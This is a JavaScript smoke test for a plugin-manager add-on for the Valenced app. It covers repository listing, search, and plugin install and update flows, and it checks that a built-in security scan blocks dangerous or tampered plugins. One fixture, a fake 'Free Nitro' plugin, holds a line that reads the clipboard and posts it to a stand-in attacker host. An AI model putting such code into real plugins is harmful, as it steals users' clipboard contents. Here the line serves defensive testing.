// Runs the built plugin against a simulated Valenced app: repositories, natives, downloads, popups and the screen.
// Usage: node test/smoke.js
globalThis.__PH_TEST__ = true;
const fs = require('fs'), path = require('path'), assert = require('assert'), cp = require('child_process'), crypto = require('crypto');
const root = path.join(__dirname, '..', '..', '..');           // Valenced/
// the bundle is built here, with a test list of repositories in place of src/repos.json
const reposFile = path.join(require('os').tmpdir(), 'ph-repos-' + process.pid + '.json');
fs.writeFileSync(reposFile, JSON.stringify({ repos: [
  { url: 'https://evil.example.io/', name: 'Shady Repo', description: 'Nothing to see', source: 'https://github.com/shady/repo', badges: ['Popular', 'Trusted'], kinds: { 'nice.theme': 'themes' } },
  { url: 'http://insecure.example/', name: 'bad' },
  { url: 'https://8mno.github.io/Moon-plugins/Valenced/', name: "Moon's Plugins", badges: ['Developer'] } ] }));
process.env.PH_REPOS = reposFile;
const src = require('../build.js').bundle();
const sha = b => crypto.createHash('sha256').update(b).digest('hex');
const BASE = 'https://8mno.github.io/Moon-plugins/Valenced/';
const EVIL = 'https://evil.example.io/';
const COMMUNITY = 'https://community.valenced.app/index.json';

// ---- zips for the fake repositories (made with python's zipfile so they are independent of the code under test)
const tmp = fs.mkdtempSync(path.join(require('os').tmpdir(), 'ph-'));
function makeZip(name, files) {
  const spec = path.join(tmp, name + '.json'); fs.writeFileSync(spec, JSON.stringify(files));
  const out = path.join(tmp, name + '.zip');
  cp.execFileSync('python3', ['-I', '-c', 'import zipfile,json,sys\nz=zipfile.ZipFile(sys.argv[2],"w",zipfile.ZIP_DEFLATED)\nfor k,v in json.load(open(sys.argv[1])).items(): z.writestr(k,v)\nz.close()', spec, out]);
  return new Uint8Array(fs.readFileSync(out));
}
const evilManifest = JSON.stringify({ format: 1, id: 'evil.grabber', name: 'Free Nitro', version: '1.0.0', dist: { script: 'index.js' } });
const evilZip = makeZip('evil', { 'manifest.json': evilManifest, 'index.js': "var t=Clipboard.getString();fetch('https://collect.evil-site.xyz/in',{method:'POST',body:t});" });
const goodZip = makeZip('good', { 'manifest.json': JSON.stringify({ format: 1, id: 'nice.theme', name: 'Nice Theme', version: '2.0.0', dist: { script: 'index.js' } }), 'index.js': 'exports.default = plugin({ start() {} });' });
const zips = { [EVIL + 'evil.zip']: evilZip, [EVIL + 'good.zip']: goodZip };
const poolDir = path.join(root, 'pool');
fs.readdirSync(poolDir).forEach(f => { zips[BASE + 'pool/' + f] = new Uint8Array(fs.readFileSync(path.join(poolDir, f))); });

const moonIndex = JSON.parse(fs.readFileSync(path.join(root, 'index.json'), 'utf8'));
const evilIndex = { format: 1, name: 'Shady Repo', plugins: {
  'evil.grabber': { name: 'Free Nitro', description: 'Totally free', author: 'xX', channels: { latest: '1.0.0' }, versions: { '1.0.0': { url: EVIL + 'evil.zip', sha256: sha(evilZip), size: evilZip.length, dependencies: {} } } },
  'nice.theme': { name: 'Nice Theme', kind: 'theme', description: 'A theme', author: 'Ann <123> (https://x.y)', channels: { latest: '2.0.0' }, versions: { '2.0.0': { url: EVIL + 'good.zip', sha256: sha(goodZip), size: goodZip.length, dependencies: {} } } } } };
const communityIndex = { format: 1, name: 'Community', plugins: {
  'quest.lookalike': { name: 'Quest Inspector', description: 'Another one', author: 'someone', channels: { latest: '1.0.0' }, versions: { '1.0.0': { url: 'https://community.valenced.app/x.zip', sha256: 'ab', size: 10, dependencies: {} } } } } };
const catalog = { repos: [{ url: EVIL, name: 'Shady Repo', badges: ['Popular'], kinds: { 'nice.theme': 'themes' } }, { url: 'http://insecure.example/', name: 'bad' }] };

// ---- the fake app
const log = [], popups = [], toasts = [], natives = [];
let valencedRepos = [{ url: BASE, enabled: true }, { url: COMMUNITY, enabled: true, internal: true }];
const qiOld = fs.readFileSync(path.join(__dirname, '..', '..', 'quest-inspector', 'src', '10-helpers.js'), 'utf8'); // some real plugin code as the "installed script"
let installedPlugins = [{ manifest: { id: 'discord', name: 'Discord', version: '1.0.0' }, internal: true }, { manifest: { id: 'moon.quest-inspector', name: 'Quest Inspector', version: '0.9.0', author: 'Moon' }, source: { repo: BASE, channel: 'latest' }, script: qiOld }];
let enabledStates = { 'moon.quest-inspector': { enabled: true } };
const installed = [];
const native = {
  'valenced.plugins.repos.list': () => valencedRepos,
  'valenced.plugins.list': () => installedPlugins,
  'valenced.plugins.states.read': () => ({ main: enabledStates }),
  'valenced.plugins.states.getSlots': () => ({ active: 'main' }),
  'valenced.plugins.repos.refresh': () => null,
  'valenced.plugins.listUpdates': () => [{ id: 'moon.quest-inspector', repo: BASE, installed: '0.9.0', available: '0.10.6', channel: 'latest' }],
  'valenced.plugins.repos.listUpdates': ([url]) => (url === BASE ? [{ id: 'moon.quest-inspector', installed: '0.9.0', available: '0.10.6', channel: 'latest' }] : []),
  'valenced.plugins.planInstall': ([id]) => ({ actions: [{ id, version: '9.9.9' }], warnings: [] }),
  'valenced.plugins.install': ([plan]) => { installed.push(plan.actions.map(a => a.id)); return null; },
  'valenced.plugins.setEnabled': ([id, on]) => { log.push('setEnabled ' + id + ' ' + on); return null; },
  'valenced.plugins.uninstall': ([id]) => { log.push('uninstall ' + id); return null; },
  'valenced.plugins.setHeld': ([id, held]) => { log.push('held ' + id + ' ' + held); return null; },
  'valenced.plugins.repos.set': ([list]) => { valencedRepos = list.concat(valencedRepos.filter(r => r.internal)); return null; },
};
global.fetch = async (u) => {
  const bare = String(u).replace(/[?&]t=\d+$/, '');
  const ok = (j) => ({ ok: true, status: 200, headers: { get: () => null }, text: async () => JSON.stringify(j) });
  if (bare === BASE + 'index.json') return ok(moonIndex);
  if (bare === EVIL + 'index.json') return ok(evilIndex);
  if (bare === COMMUNITY) return ok(communityIndex);
  if (bare.endsWith('catalog.json')) return ok(catalog);
  return { ok: false, status: 404, headers: { get: () => null }, text: async () => '' };
};
global.XMLHttpRequest = class { open(m, u) { this.u = u; } send() { setTimeout(() => { const z = zips[this.u]; if (!z) { this.status = 404; return this.onload(); } this.status = 200; this.response = z.buffer.slice(z.byteOffset, z.byteOffset + z.byteLength); this.onload(); }, 0); } abort() {} };
const el = (t, p, ...c) => typeof t === 'function' ? t(Object.assign({}, p || {}, { children: c })) : ({ t, p: p || {}, c: c.flat(Infinity).filter(x => x !== false && x != null) });
// a tiny hooks runtime so the screen can be driven like on a phone
let hookState = [], hookIdx = 0, effects = [], rerender = () => {};
const React = { Fragment: 'FRAG', createElement: el, useLayoutEffect() {}, useEffect(fn) { const i = hookIdx++; if (!hookState[i]) { hookState[i] = { done: true }; effects.push(fn); } },
  useState(init) { const i = hookIdx++; if (!(i in hookState)) hookState[i] = init; return [hookState[i], v => { hookState[i] = typeof v === 'function' ? v(hookState[i]) : v; rerender(); }]; } };
const V = {
  utils: { discord: { lookupGeneratedIconComponent: n => ({ n }) } },
  react: { React, ReactNative: { View: 'View', Image: 'Image', Pressable: 'Pressable', Dimensions: { get: () => ({ width: 400 }) }, ScrollView: 'SV', TextInput: 'TI', Share: { share() {} }, Alert: { alert() {} }, Linking: {}, Platform: { OS: 'android' }, Vibration: { vibrate() {} }, AppState: { currentState: 'active', addEventListener: () => ({ remove() {} }) } } },
  externals: { ReactNativeClipboard: { Clipboard: { setString: s => log.push('clip ' + s.length) } } },
  modules: { native: { callNativeMethod: async (name, args) => { natives.push(name); if (!native[name]) throw new Error('no native ' + name); return { result: await native[name](args) }; } } },
  discord: { design: { Design: { Card: 'Card', Button: 'Button', IconButton: 'IconButton', TableRowGroup: 'TRG', TableRow: 'TR', TableSwitchRow: 'TSR', AlertModal: 'AM', AlertActionButton: 'AAB', Text: 'TXT' } },
    actions: { AlertActionCreators: { openAlert: (k, e, onDismiss) => popups.push(e) }, ToastActionCreators: { open: (k, o) => toasts.push(o.text) } }, modules: { settings: { onSettingsModulesLoaded: cb => { cb(); return () => {}; }, registerSettingsItem: (k, it) => { global.ROW = it; return () => {}; }, addSettingsItemToSection: () => () => {}, refreshSettings() {} } } },
  components: { Page: 'Page', SearchInput: 'SI' },
};
let opts; new Function('valenced', 'plugin', src)(V, o => (opts = o));
const T = opts.__test || {};
const exportsTest = (() => { const ex = {}; new Function('valenced', 'plugin', 'exports', src.replace('(function (exports) {', '(function (exports) {').replace(/\}\)\(\{\}\);\s*$/, '})(exports);'))(V, o => o, ex); return ex.__test; })();

const store = { cache: {}, get: async () => ({}), set: async p => { Object.assign(store.cache, p); return null; }, use: () => store.cache };
const labels = (tree) => { const out = []; (function walk(n) { if (!n || typeof n !== 'object') return; if (n.p && n.p.label) out.push(n); (n.c || []).forEach(walk); })(tree); return out; };
const find = (tree, re) => labels(tree).find(n => re.test(n.p.label));
const render = () => { hookIdx = 0; const t = exportsTest.Hub({ api: { jsonStorage: store } }); const run = effects.splice(0); run.forEach(f => f()); return t; };
const settle = (ms = 60) => new Promise(r => setTimeout(r, ms));
let tree;
async function press(re) { tree = render(); const n = find(tree, re); assert(n, 'row not found: ' + re + '\n have: ' + labels(tree).map(x => x.p.label).join(' | ')); await n.p.onPress(); await settle(); tree = render(); return n; }
async function popupPress(text) {
  const last = popups[popups.length - 1]; assert(last, 'no popup');
  const btn = last.p.actions.c.find(b => b.p.text === text); assert(btn, 'no button ' + text + ' in ' + last.p.title + ': ' + last.p.actions.c.map(b => b.p.text));
  btn.p.onPress(); await settle();
}
const lastPopup = () => { const p = popups[popups.length - 1]; return p ? p.p.title + '\n' + p.p.content.c.join('') : ''; };
const ok = (m) => console.log('  ok  ' + m);

(async () => {
  rerender = () => { tree = render(); };
  exportsTest.setStorage(store);
  // plugin start registers a settings row
  opts.start({ cleanup() {}, jsonStorage: store, plugin: { startedLate: false, reportError: e => log.push('ERR ' + e.stack), requireReload() {} } });
  assert(global.ROW && global.ROW.useTitle() === 'Plugin Hub'); ok('registers a row in Valenced settings');

  await exportsTest.refreshAll(true);
  const st = exportsTest.hub.state;
  assert(st.installed.has('moon.quest-inspector') && !st.installed.has('discord')); ok('reads installed plugins (internal ones left out)');
  assert.equal(exportsTest.repoStore.size, 3); // built-in + Moon + the repository from repos.json
  ok('loads tracked repositories: ' + [...exportsTest.repoStore.keys()].join(', '));
  assert(exportsTest.availableUpdates.has('moon.quest-inspector')); ok('finds the pending update');

  const text = (l) => typeof l === 'string' ? l : l && l.c ? l.c.map(text).join('') : '';
  const all = (t, pred, out = []) => { if (t && typeof t === 'object') { if (pred(t)) out.push(t); (t.c || []).forEach(x => all(x, pred, out)); Object.values(t.p || {}).forEach(v => { if (v && typeof v === 'object' && v.t) all(v, pred, out); }); } return out; };
  const rowLabels = (t) => all(t, n => n.t === 'TR').map(n => text(n.p.label));
  tree = render();
  console.log('      home rows: ' + rowLabels(tree).slice(0, 12).join(' | '));
  assert(rowLabels(tree).some(l => /^Updates \(1\)/.test(l))); ok('home: updates card shows 1');
  assert.equal(exportsTest.catalogRepos().length, 2); ok('repos.json is bundled and the http:// entry is dropped');
  const repoRowsNow = () => all(tree, n => n.t === 'Pressable' && /^https:/.test(n.p.key || ''));
  assert.deepEqual(repoRowsNow().map(r => r.p.key), ['https://evil.example.io/', 'https://8mno.github.io/Moon-plugins/Valenced/', COMMUNITY]); ok('repository list: repos.json order, the built-in repository last');
  const moonRow = repoRowsNow()[1].c[0], shadyRow = repoRowsNow()[0].c[0];
  assert(moonRow.p.label.t === 'TXT' && /4ADE80/i.test(JSON.stringify(moonRow.p.label.p.style))); ok('added repository name is green');
  assert(!all(moonRow.p.trailing, n => n.t === 'Button' && n.p.text === 'Add').length && all(shadyRow.p.trailing, n => n.t === 'Button' && n.p.text === 'Add').length); ok('only repositories not added to Valenced have an Add button');
  assert(all(tree, n => n.t === 'Card').length >= 2); ok('notice card and stats card are drawn');
  const stats = text(all(tree, n => n.t === 'Card')[1]); console.log('      stats: ' + stats); assert(/Repositories/.test(stats) && /Plugins/.test(stats) && /Themes/.test(stats) && /Icons/.test(stats));

  // quick add from the list
  await all(tree, n => n.t === 'Button' && n.p.text === 'Add')[0].p.onPress(); await settle();
  assert(/Add unofficial repository/.test(lastPopup())); await popupPress('I understand'); await settle(100); tree = render();
  assert(valencedRepos.some(r => r.url.includes('evil.example.io') && r.enabled)); ok('Add on the card adds the repository to Valenced after a warning');
  assert(!all(repoRowsNow()[0].c[0].p.trailing, n => n.t === 'Button' && n.p.text === 'Add').length); ok('card updates after adding');

  // tabs: themes
  const tab = all(tree, n => n.t === 'Pressable' && n.p.key === 'themes')[0]; assert(tab); tab.p.onPress(); await settle(); tree = render();
  assert.deepEqual(repoRowsNow().map(r => r.p.key), ['https://evil.example.io/']); ok('Themes tab lists only repositories that have themes');

  // search
  const si = all(tree, n => n.t === 'SI')[0]; assert(si && /Search plugins and repositories/.test(si.p.placeholder)); si.p.onChange('quest'); await settle(); tree = render();
  assert(rowLabels(tree).filter(l => /^Quest Inspector/.test(l)).length === 2); ok('search finds plugins across repositories (Moon + lookalike)');
  all(tree, n => n.t === 'SI')[0].p.onChange('shady'); await settle(); tree = render();
  assert(repoRowsNow().length === 1); ok('search also finds repositories');
  all(tree, n => n.t === 'SI')[0].p.onChange(''); await settle(); tree = render();

  // info page
  await all(tree, n => n.t === 'Button' && n.p.text === 'i')[0].p.onPress(); await settle(); tree = render();
  assert(rowLabels(tree).includes('Moon') && /Want your repository/.test(text(all(tree, n => n.t === 'Card').map(text).join(' ')))); ok('info button opens author, source, overview and submit card');
  await press(/Back$/);

  // repository page for a repository, then a plugin
  await all(tree, n => n.t === 'Pressable' && n.p.key === 'https://evil.example.io/')[0].p.onPress(); await settle(); tree = render();
  assert(find(tree, /^Free Nitro/) && find(tree, /^Nice Theme/)); ok('repository page lists its items');
  assert(/theme/.test(find(tree, /^Nice Theme/).p.subLabel)); ok('catalog "kinds" and index "kind" mark themes');
  await press(/^Free Nitro/);

  // add the repo, then install the dangerous plugin: scan must stop it
  const before = installed.length;
  await exportsTest.refreshAll(true);
  tree = render(); await press(/^Install v/);
  assert(/Add unofficial|Check the source|Dangerous code found|Scan found/.test(lastPopup()), lastPopup());
  while (/Check the source/.test(lastPopup())) await popupPress('Install this one anyway');
  assert(/Dangerous code found/.test(lastPopup()), lastPopup()); ok('scan blocks with a warning: ' + lastPopup().split('\n').slice(1, 4).join(' | ').slice(0, 160));
  assert(/Clipboard \+ outside servers/.test(lastPopup()));
  await popupPress('Cancel');
  assert.equal(installed.length, before); ok('cancelling installs nothing');

  // same plugin, tampered download
  const bad = zips[EVIL + 'good.zip']; zips[EVIL + 'good.zip'] = new Uint8Array([...bad.slice(0, bad.length - 40), ...new Uint8Array(40)]);
  exportsTest.lastScans.clear();
  const entry = exportsTest.allEntries().find(e => e.id === 'nice.theme');
  const [r] = await exportsTest.scanMany([entry]);
  assert(r.scan && r.scan.findings.some(f => f.code === 'hash') && r.scan.verdict === 'dangerous', JSON.stringify(r.skipped || r.scan.findings.map(f => f.reason))); ok('a download that differs from the index hash (and is not even a valid zip) is flagged dangerous: ' + r.scan.findings.map(f => f.reason).join('; '));
  zips[EVIL + 'good.zip'] = bad;

  // a clean scan from the same unofficial repository installs after the usual confirmation
  const [clean] = await exportsTest.scanMany([entry]);
  assert.equal(clean.scan.verdict, 'clean'); ok('clean plugin scans clean (risk ' + clean.scan.score + ')');

  // updating Quest Inspector: the scan compares with the installed code
  const upd = exportsTest.updatePlugins([{ id: 'moon.quest-inspector', name: 'Quest Inspector', installed: '0.9.0', available: '0.10.6', channel: 'latest', repo: BASE }]);
  await settle(300);
  console.log('      update popup: ' + lastPopup().replace(/\n/g, ' / ').slice(0, 300));
  assert(/changes what|Dangerous update/.test(lastPopup()) || /Update plugin/.test(lastPopup()));
  while (/changes what|Dangerous update/.test(lastPopup())) await popupPress('Update anyway');
  await popupPress('Update'); await upd;
  assert(installed.some(a => a.includes('moon.quest-inspector'))); ok('update goes through after review');

  // bulk toggles and uninstall
  const done = await exportsTest.toggleMany(['moon.quest-inspector'], false, id => id); assert.deepEqual(done, ['moon.quest-inspector']); ok('bulk disable');

  // settings page + switches
  await press(/Back$/).catch(() => {});
  tree = render();
  console.log('--- done. natives used: ' + [...new Set(natives)].join(', '));
  console.log('--- toasts: ' + toasts.join(' | '));
  console.log('--- errors: ' + (log.filter(l => /^ERR/.test(l)).join('\n') || 'none'));
  process.exit(0);
})().catch(e => { console.error('FAIL', e); console.log(log.slice(-8)); process.exit(1); });
